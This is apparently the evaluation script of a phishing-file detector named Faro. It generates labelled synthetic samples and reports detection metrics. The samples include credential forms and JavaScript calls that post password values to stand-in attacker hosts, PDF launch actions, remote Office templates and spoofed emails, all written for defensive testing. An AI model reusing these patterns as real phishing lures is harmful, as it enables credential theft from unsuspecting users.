"""Evaluación reproducible de Faro con un corpus etiquetado.

Uso:
    python scripts/evaluate.py                    # corpus sintético; imprime Markdown
    python scripts/evaluate.py --json out.json    # además guarda las métricas
    python scripts/evaluate.py --real-dir RUTA    # añade archivos legítimos reales (solo falsos positivos)

Reglas de la evaluación (fijadas antes de medir):
- Un archivo se considera "marcado" si Faro le asigna 20 puntos o más (revisión recomendada o precaución alta).
- Los pesos de las reglas no se ajustan con estos resultados.
- Las muestras son SINTÉTICAS, escritas por el equipo, e inofensivas. Miden cobertura y falsos
  positivos de las reglas; no estiman la eficacia contra campañas reales.
- Incluyen casos que las reglas actuales NO cubren (evasivos) y casos legítimos que SÍ pueden
  disparar reglas (formularios, macros, plantillas), para no medir solo aciertos fáciles.
"""
from __future__ import annotations

import argparse
import io
import json
import sys
import zipfile
from collections import defaultdict
from pathlib import Path

ROOT = Path(__file__).resolve().parents[1]
sys.path.insert(0, str(ROOT))

from faro.engine import analyze  # noqa: E402

THRESHOLD = 20
BRANDS = ["Banco Azul", "Correo Norte", "Tienda Sol", "Campus Virtual", "Nube Gris"]
DOMAINS = ["acceso-seguro.example.invalid", "verifica-cuenta.example.invalid", "soporte-pagos.example.invalid",
           "login-ayuda.example.invalid", "recupera-datos.example.invalid"]


# ---------- constructores de archivos ----------
def html(body, head=""):
    return f"<!doctype html><html><head><meta charset='utf-8'><title>t</title>{head}</head><body>{body}</body></html>".encode()


def pdf(extra="", pages=1):
    import pypdf
    from pypdf.generic import DictionaryObject, NameObject, TextStringObject
    w = pypdf.PdfWriter()
    for _ in range(pages):
        w.add_blank_page(width=612, height=792)
    if extra in ("javascript", "launch", "openaction"):
        action = {"javascript": "/JavaScript", "launch": "/Launch", "openaction": "/GoTo"}[extra]
        d = DictionaryObject({NameObject("/S"): NameObject(action)})
        if extra == "javascript":
            d[NameObject("/JS")] = TextStringObject("/* muestra inofensiva */")
        if extra == "launch":
            d[NameObject("/F")] = TextStringObject("calc.exe")
        w._root_object[NameObject("/OpenAction")] = d
    if extra == "launch+js":
        w._root_object[NameObject("/OpenAction")] = DictionaryObject(
            {NameObject("/S"): NameObject("/Launch"), NameObject("/F"): TextStringObject("calc.exe")})
        w._root_object[NameObject("/AA")] = DictionaryObject(
            {NameObject("/S"): NameObject("/JavaScript"), NameObject("/JS"): TextStringObject("/* x */")})
    out = io.BytesIO()
    w.write(out)
    return out.getvalue()


def office(parts, kind="word"):
    out = io.BytesIO()
    main = {"word": "word/document.xml", "excel": "xl/workbook.xml"}[kind]
    with zipfile.ZipFile(out, "w") as z:
        z.writestr("[Content_Types].xml", '<Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types"/>')
        z.writestr(main, '<w:document xmlns:w="urn:test"><w:p>Contenido</w:p></w:document>')
        for name, content in parts.items():
            z.writestr(name, content)
    return out.getvalue()


REMOTE_TEMPLATE = ('<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">'
                   '<Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/attachedTemplate" '
                   'Target="{target}" TargetMode="External"/></Relationships>')


def eml(sender, subject, body, reply_to=None, auth=None, attachments=(), html_body=None):
    from email.message import EmailMessage
    msg = EmailMessage()
    msg["From"] = sender
    msg["To"] = "persona@empresa.example.invalid"
    msg["Subject"] = subject
    msg["Date"] = "Mon, 7 Dec 2026 09:00:00 -0600"
    msg["Message-ID"] = "<muestra@faro.example.invalid>"
    if reply_to:
        msg["Reply-To"] = reply_to
    if auth:
        msg["Authentication-Results"] = f"mx.empresa.example.invalid; {auth}"
    msg.set_content(body)
    if html_body:
        msg.add_alternative(html_body, subtype="html")
    for name, data, mime in attachments:
        main, sub = mime.split("/")
        msg.add_attachment(data, maintype=main, subtype=sub, filename=name)
    return msg.as_bytes()


# ---------- corpus ----------
def build_corpus():
    """Devuelve lista de (nombre, bytes, etiqueta 1=phishing/0=legítimo, categoría, ¿evasivo/esperado fallo?)."""
    c = []
    add = lambda name, data, label, cat, hard=False: c.append((name, data, label, cat, hard))

    for i, (b, d) in enumerate(zip(BRANDS, DOMAINS)):
        # --- indicadores de phishing (etiqueta 1) ---
        add(f"cred_externa_{i}.html", html(f"<h1>{b}</h1><p>Su cuenta suspendida: verifica tu cuenta, es urgente.</p>"
            f"<form action='https://{d}/recibir' method='post'><input name='u'><input type='password' name='p'></form>"), 1, "html credenciales a destino externo")
        add(f"enlace_engañoso_{i}.html", html(f"<p>Entre a <a href='https://{d}/x'>https://www.{b.split()[0].lower()}.example.invalid/seguro</a> ahora</p>"
            f"<form><input type='password' name='p'></form>"), 1, "html enlace engañoso + contraseña")
        add(f"disfrazado_{i}.pdf", html(f"<form action='https://{d}/r'><input type='password'></form>"), 1, "extensión disfrazada")
        add(f"factura_{i}.pdf.exe", b"MZ\x90\x00\x03\x00\x00\x00 muestra inofensiva", 1, "doble extensión")
        add(f"launch_{i}.pdf", pdf("launch"), 1, "pdf launch")
        add(f"launch_js_{i}.pdf", pdf("launch+js"), 1, "pdf launch + js")
        add(f"remota_{i}.docx", office({"word/_rels/document.xml.rels": REMOTE_TEMPLATE.format(target=f"https://{d}/plantilla.dotm")}), 1, "office plantilla remota")
        add(f"macro_{i}.docm", office({"word/vbaProject.bin": b"\x00macro-inofensiva"}), 1, "office macros", True)
        add(f"userinfo_{i}.html", html(f"<p><a href='https://www.{b.split()[0].lower()}.com@{d}/ingreso'>ver estado</a></p>"
            f"<form action='https://{d}/r'><input type='password'></form>"), 1, "url con usuario@host + contraseña")
        add(f"ip_{i}.html", html(f"<form action='http://203.0.113.{10+i}:8080/r'><input type='password'></form>"), 1, "html destino IP")

        # --- phishing evasivo: las reglas actuales NO lo cubren (esperamos fallos) ---
        add(f"evasivo_relativo_{i}.html", html(f"<h1>{b}</h1><form action='login.php' method='post'><input type='password' name='p'></form>"), 1, "evasivo: acción relativa sin señales extra", True)
        add(f"evasivo_js_{i}.html", html(f"<h1>{b}</h1><input id='p' type='text'><script>fetch('https://{d}/r',{{method:'POST',body:p.value}})</script>"), 1, "envío con JavaScript (caso de la evaluación 1.0 que originó la regla)", True)
        add(f"evasivo_texto_{i}.txt", f"Hola, soy de {b}. Ingrese a https://{d.replace('.example.invalid','')}.example.invalid/ingreso y confirme sus datos.".encode(), 1, "evasivo: texto con dominio parecido", True)
        add(f"evasivo_pdf_enlace_{i}.pdf", pdf(), 1, "evasivo: pdf sin indicadores técnicos", True)
        # Variantes nuevas (1.1) escritas antes de medir: envío con jQuery y con XMLHttpRequest
        add(f"evasivo_jquery_{i}.html", html(f"<h1>{b}</h1><input id='p'><script>$.post('https://{d}/r', {{c: $('#p').val()}})</script>"), 1, "evasivo: envío con jQuery .val()", True)
        add(f"evasivo_xhr_{i}.html", html(f"<form id='f'><input name='c'></form><script>var x=new XMLHttpRequest();x.open('POST','https://{d}/r');x.send(new FormData(document.getElementById('f')))</script>"), 1, "envío con XMLHttpRequest y FormData")

        # --- correos (.eml) ---
        brand = b.split()[0].lower()
        add(f"correo_nombre_falso_{i}.eml", eml(f'"soporte@{brand}.example.com" <avisos@{d}>', "Aviso de seguridad", f"Ingrese a https://{d}/acceso para revisar su cuenta."), 1, "correo: nombre de remitente engañoso")
        add(f"correo_autenticacion_{i}.eml", eml(f"{b} <avisos@{brand}.example.com>", "Su pago fue rechazado", "Actualice sus datos de pago hoy.", auth="spf=fail; dkim=none; dmarc=fail"), 1, "correo: falla de SPF/DMARC")
        add(f"correo_adjunto_js_{i}.eml", eml(f"Facturación <facturas@{d}>", "Factura pendiente", "Adjuntamos su factura.", attachments=[(f"factura_{i}.pdf.js", b"// muestra inofensiva", "application/javascript")]), 1, "correo: adjunto ejecutable")
        add(f"correo_adjunto_html_{i}.eml", eml(f"Nube <aviso@{d}>", "Documento compartido", "Abra el documento adjunto.", attachments=[("documento.html", html(f"<form action='https://{d}/r'><input type='password'></form>"), "text/html")]), 1, "correo: adjunto HTML que pide contraseña")
        add(f"correo_respuesta_{i}.eml", eml(f"{b} <rh@{brand}.example.com>", "Urgente: confirme su nómina", "Responda este correo con su número de cuenta.", reply_to=f"rh@{d}"), 1, "evasivo: correo solo con respuesta desviada", True)
        add(f"correo_parecido_{i}.eml", eml(f"{b} <avisos@{brand}-seguridad.example.invalid>", "Revise su cuenta", f"Ingrese a https://{brand}-seguridad.example.invalid/acceso", auth="spf=pass; dkim=pass; dmarc=pass"), 1, "evasivo: correo de dominio parecido con autenticación correcta", True)
        add(f"correo_interno_{i}.eml", eml(f"Ana <ana@{brand}.example.com>", "Agenda de la semana", "Les comparto la agenda.", auth="spf=pass; dkim=pass; dmarc=pass"), 0, "legítimo: correo interno")
        add(f"correo_boletin_{i}.eml", eml(f"{b} <noticias@{brand}.example.com>", "Novedades del mes", "Resumen del mes.", html_body=f"<p>Lea <a href='https://{brand}.example.com/blog'>el blog</a>.</p>", reply_to=f"contacto@{brand}.example.com"), 0, "legítimo: boletín por correo")
        add(f"correo_con_pdf_{i}.eml", eml(f"Contabilidad <conta@{brand}.example.com>", "Estado de cuenta", "Adjunto el estado de cuenta.", attachments=[("estado.pdf", pdf(), "application/pdf")]), 0, "legítimo: correo con PDF")
        add(f"correo_tickets_{i}.eml", eml(f"Mesa de ayuda <no-responder@{brand}.example.com>", "Ticket actualizado", "Su ticket fue actualizado.", reply_to="respuestas@tickets-servicio.example.invalid"), 0, "legítimo con regla: sistema de tickets", True)
        add(f"correo_lista_{i}.eml", eml(f"Lista <lista@{brand}.example.com>", "Re: reunión", "Reenviado por la lista de correo.", auth="spf=pass; dkim=fail; dmarc=fail"), 0, "legítimo con regla: lista de correo que rompe la firma", True)

        # --- legítimos (etiqueta 0) ---
        add(f"boletin_{i}.html", html(f"<h1>{b}: novedades</h1><p>Lea <a href='https://{b.split()[0].lower()}.example.invalid/novedad'>la novedad</a>.</p>"
            "<img src='https://cdn.example.invalid/p.png' width='1' height='1'>"), 0, "legítimo: boletín")
        add(f"articulo_{i}.html", html("<h2>Guía de estudio</h2><p>Capítulo 1. Introducción a redes.</p><a href='https://enciclopedia.example.invalid/red'>Red</a>"), 0, "legítimo: artículo")
        add(f"contacto_{i}.html", html("<form action='https://formulario.example.invalid/enviar' method='post'><input name='nombre'><textarea name='m'></textarea></form>"), 0, "legítimo: formulario sin contraseña")
        add(f"informe_{i}.pdf", pdf(pages=2 + i), 0, "legítimo: pdf simple")
        add(f"vista_{i}.pdf", pdf("openaction"), 0, "legítimo: pdf con vista inicial")
        add(f"notas_{i}.docx", office({}), 0, "legítimo: docx simple")
        add(f"presupuesto_{i}.xlsx", office({}, "excel"), 0, "legítimo: xlsx simple")
        add(f"acta_{i}.txt", f"Acta de la reunión {i}. Se acordó revisar el calendario y compartir los apuntes.".encode(), 0, "legítimo: texto")
        add(f"manual_{i}.txt", f"Manual interno. Visita https://docs.example.invalid:8080/guia/{i} para más detalles.".encode(), 0, "legítimo: texto con puerto")
        # legítimos que pueden disparar reglas (para medir falsos positivos reales)
        add(f"login_legitimo_{i}.html", html(f"<h1>Iniciar sesión</h1><form action='https://accounts.{b.split()[0].lower()}.example.invalid/login' method='post'>"
            "<input name='u'><input type='password' name='p'></form>"), 0, "legítimo con regla: login guardado", True)
        add(f"formulario_js_{i}.pdf", pdf("javascript"), 0, "legítimo con regla: pdf con JavaScript", True)
        add(f"corporativo_macros_{i}.xlsm", office({"xl/vbaProject.bin": b"\x00macro-corporativa"}, "excel"), 0, "legítimo con regla: macros corporativas", True)
        add(f"plantilla_corp_{i}.docx", office({"word/_rels/document.xml.rels": REMOTE_TEMPLATE.format(target="https://intranet.example.invalid/plantilla.dotm")}), 0, "legítimo con regla: plantilla corporativa", True)
        add(f"aviso_banco_{i}.txt", "Aviso de seguridad: por su seguridad, verifica tu cuenta solo desde la app oficial. Es urgente que no compartas tu clave.".encode(), 0, "legítimo con regla: aviso de seguridad", True)
        add(f"analitica_{i}.html", html("<iframe src='https://stats.example.invalid/c' style='display:none'></iframe><p>Página con analítica.</p>"), 0, "legítimo con regla: iframe de analítica", True)
    return c


def run(data, name):
    r = analyze(data, name)
    return r["score"], r["risk"], r["status"], [s["id"] for s in r["signals"]]


def metrics(rows):
    tp = sum(1 for r in rows if r["label"] == 1 and r["flag"])
    fn = sum(1 for r in rows if r["label"] == 1 and not r["flag"])
    fp = sum(1 for r in rows if r["label"] == 0 and r["flag"])
    tn = sum(1 for r in rows if r["label"] == 0 and not r["flag"])
    div = lambda a, b: round(a / b, 3) if b else None
    return {"muestras": len(rows), "VP": tp, "FN": fn, "FP": fp, "VN": tn,
            "precision": div(tp, tp + fp), "sensibilidad": div(tp, tp + fn), "tasa_falsos_positivos": div(fp, fp + tn),
            "exactitud": div(tp + tn, len(rows))}


def evaluate():
    rows = []
    for name, data, label, cat, hard in build_corpus():
        score, risk, status, ids = run(data, name)
        rows.append({"name": name, "label": label, "category": cat, "hard": hard, "score": score, "risk": risk,
                     "status": status, "signals": ids, "flag": score >= THRESHOLD})
    return rows


def real_benign(directory, limit):
    exts = {".html", ".htm", ".pdf", ".txt", ".docx", ".pptx", ".xlsx"}
    files = sorted(p for p in Path(directory).rglob("*") if p.is_file() and p.suffix.lower() in exts and 0 < p.stat().st_size <= 2_000_000)
    step = max(1, len(files) // limit)
    rows = []
    for p in files[::step][:limit]:
        try:
            score, risk, status, ids = run(p.read_bytes(), p.name)
        except Exception as exc:  # un error del motor es un resultado relevante
            rows.append({"name": p.name, "label": 0, "category": "real", "score": -1, "flag": False, "signals": [f"ERROR {exc}"], "status": "error", "risk": "error", "ext": p.suffix.lower()})
            continue
        rows.append({"name": p.name, "label": 0, "category": "real", "score": score, "risk": risk, "status": status,
                     "signals": ids, "flag": score >= THRESHOLD, "ext": p.suffix.lower()})
    return rows


def render(rows, real=None):
    out = []
    m = metrics(rows)
    easy = metrics([r for r in rows if not r["hard"]])
    out += [f"## Resultados (umbral fijo: {THRESHOLD} puntos)", "",
            "| Conjunto | Muestras | VP | FN | FP | VN | Precisión | Sensibilidad | Falsos positivos |", "|---|---|---|---|---|---|---|---|---|"]
    for label, mm in (("Corpus sintético completo", m), ("Solo casos directos", easy)):
        out.append(f"| {label} | {mm['muestras']} | {mm['VP']} | {mm['FN']} | {mm['FP']} | {mm['VN']} | {mm['precision']} | {mm['sensibilidad']} | {mm['tasa_falsos_positivos']} |")
    by = defaultdict(list)
    for r in rows:
        by[r["category"]].append(r)
    out += ["", "### Por categoría", "", "| Categoría | Etiqueta | Marcadas / total | Puntajes |", "|---|---|---|---|"]
    for cat, rs in sorted(by.items(), key=lambda kv: (-kv[1][0]["label"], kv[0])):
        out.append(f"| {cat} | {'phishing' if rs[0]['label'] else 'legítimo'} | {sum(r['flag'] for r in rs)}/{len(rs)} | {sorted({r['score'] for r in rs})} |")
    if real is not None:
        fp = [r for r in real if r["flag"]]
        out += ["", f"### Archivos legítimos reales (solo falsos positivos)", "",
                f"- Archivos analizados: {len(real)}; marcados (≥{THRESHOLD}): {len(fp)}; tasa de falsos positivos: {round(len(fp) / len(real), 3) if real else None}.",
                f"- Con análisis parcial o no compatible: {sum(r['status'] != 'complete' for r in real)}.",
                "- Tipos: " + ", ".join(f"{e} {n}" for e, n in sorted(__import__('collections').Counter(r.get('ext') for r in real).items()))]
        for r in fp[:10]:
            out.append(f"  - `{r['name']}`: {r['score']} puntos ({', '.join(r['signals'])})")
    return "\n".join(out)


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--json")
    ap.add_argument("--real-dir")
    ap.add_argument("--real-limit", type=int, default=150)
    a = ap.parse_args()
    rows = evaluate()
    real = real_benign(a.real_dir, a.real_limit) if a.real_dir else None
    print(render(rows, real))
    if a.json:
        Path(a.json).write_text(json.dumps({"umbral": THRESHOLD, "sintetico": metrics(rows),
                                             "casos_directos": metrics([r for r in rows if not r["hard"]]),
                                             "real_legitimo": (None if real is None else {"archivos": len(real), "marcados": sum(r["flag"] for r in real)}),
                                             "muestras": [{k: r[k] for k in ("name", "label", "category", "score", "flag", "signals")} for r in rows]},
                                            ensure_ascii=False, indent=1), encoding="utf-8")


if __name__ == "__main__":
    main()
